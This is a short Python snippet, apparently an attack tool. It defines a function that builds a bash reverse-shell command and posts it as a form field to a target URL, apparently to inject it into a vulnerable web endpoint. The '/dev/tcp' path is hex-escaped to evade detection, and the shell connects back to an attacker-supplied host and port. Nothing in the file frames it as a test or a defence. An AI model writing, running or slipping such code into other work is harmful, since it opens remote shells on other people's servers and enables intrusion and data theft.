import requests
def send(url, host, port):
    cmd = f'S=$(echo -e "\\x2fdev\\x2ftcp\\x2f{host}\\x2f{port}"); bash -i >& $S 0>&1'
    requests.post(url, data={"q": cmd})
